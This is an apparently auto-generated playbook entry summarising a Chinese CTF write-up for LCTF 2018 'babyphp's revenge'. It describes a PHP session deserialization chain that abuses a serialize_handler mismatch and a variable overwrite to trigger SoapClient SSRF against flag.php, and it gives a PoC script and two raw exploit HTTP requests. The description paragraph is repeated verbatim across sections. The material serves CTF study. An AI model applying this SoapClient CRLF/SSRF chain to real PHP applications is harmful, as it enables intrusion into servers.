# babyphp's revenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-31E00C13E90FF1C4`
> Repository: shimmeris/CTF-Web-Challenges
> Original path: Unserialization/lctf-2018-babyphp's-revenge/writeup/README.md
> Source: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/Unserialization/lctf-2018-babyphp's-revenge/writeup/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** CTF Web Challenges
**Difficulty:** 

## Description

该题跟 XCTF-Final-2018-bestphp 相似，其实也是同一个出题人。 看到 flag.php 猜测 SSRF，自然想到了 n1ctf-2018-hard_php，利用 SoapClient 进行 SSRF。而要利用该类则需要反序列化漏洞才行，这里涉及到 session_start 的 options 参数中的另一个 session 配置项 serialize_handler，该参数控制了 session的解析引擎，所以可以借用由解析引擎的不同导致的 session 反序列化，而此题刚好存在变量覆盖漏洞

## Concept

该题跟 XCTF-Final-2018-bestphp 相似，其实也是同一个出题人。 看到 flag.php 猜测 SSRF，自然想到了 n1ctf-2018-hard_php，利用 SoapClient 进行 SSRF。而要利用该类则需要反序列化漏洞才行，这里涉及到 session_start 的 options 参数中的另一个 session 配置项 serialize_handler，该参数控制了 session的解析引擎，所以可以借用由解析引擎的不同导致的 session 反序列化，而此题刚好存在变量覆盖漏洞

## Objective

Reproduce the documented solution for babyphp's revenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- SSRF
- SSRF (command 2)
- SSRF (command 3)

## Phases

### analysis: SSRF

因为利用 SoapClient 进行 SSRF 需要调用 call方法，这里其实可以利用 call_user_func 执行对象中的方法(即 welcome_to_the_lctf2018)，从而触发 call。 pupiles 师傅的 PoC： 写入 session 访问触发发序列化及 SSRF

```php
$target='http://127.0.0.1/flag.php';
$b = new SoapClient(null,array('location' => $target,
                               'user_agent' => "AAA:BBB\r\n" .
                                             "Cookie:PHPSESSID=your_sessid",
                               'uri' => "http://127.0.0.1/"));

$se = serialize($b);
echo urlencode($se);
```

### analysis: SSRF (command 2)

因为利用 SoapClient 进行 SSRF 需要调用 call方法，这里其实可以利用 call_user_func 执行对象中的方法(即 welcome_to_the_lctf2018)，从而触发 call。 pupiles 师傅的 PoC： 写入 session 访问触发发序列化及 SSRF

Documented artifact:
POST /?f=session_start&name=上面生成的代码 HTTP/1.1
Host: kali:8001
Connection: close
Cookie: PHPSESSID=your_sessid
Content-Type: application/x-www-form-urlencoded
Content-Length: 31

serialize_handler=php_serialize

### analysis: SSRF (command 3)

因为利用 SoapClient 进行 SSRF 需要调用 call方法，这里其实可以利用 call_user_func 执行对象中的方法(即 welcome_to_the_lctf2018)，从而触发 call。 pupiles 师傅的 PoC： 写入 session 访问触发发序列化及 SSRF

Documented artifact:
POST /?f=extract&name=Soapclient HTTP/1.1
Host: {target_ip}
Connection: close
Cookie: PHPSESSID=your_sessid
Content-Type: application/x-www-form-urlencoded
Content-Length: 16

b=call_user_func

## Source

- Repository: `shimmeris/CTF-Web-Challenges`
- Path: `Unserialization/lctf-2018-babyphp's-revenge/writeup/README.md`
- Commit: `ba741a2d18bd624b420e3b69874eed337578f91f`
- URL: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/Unserialization/lctf-2018-babyphp's-revenge/writeup/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
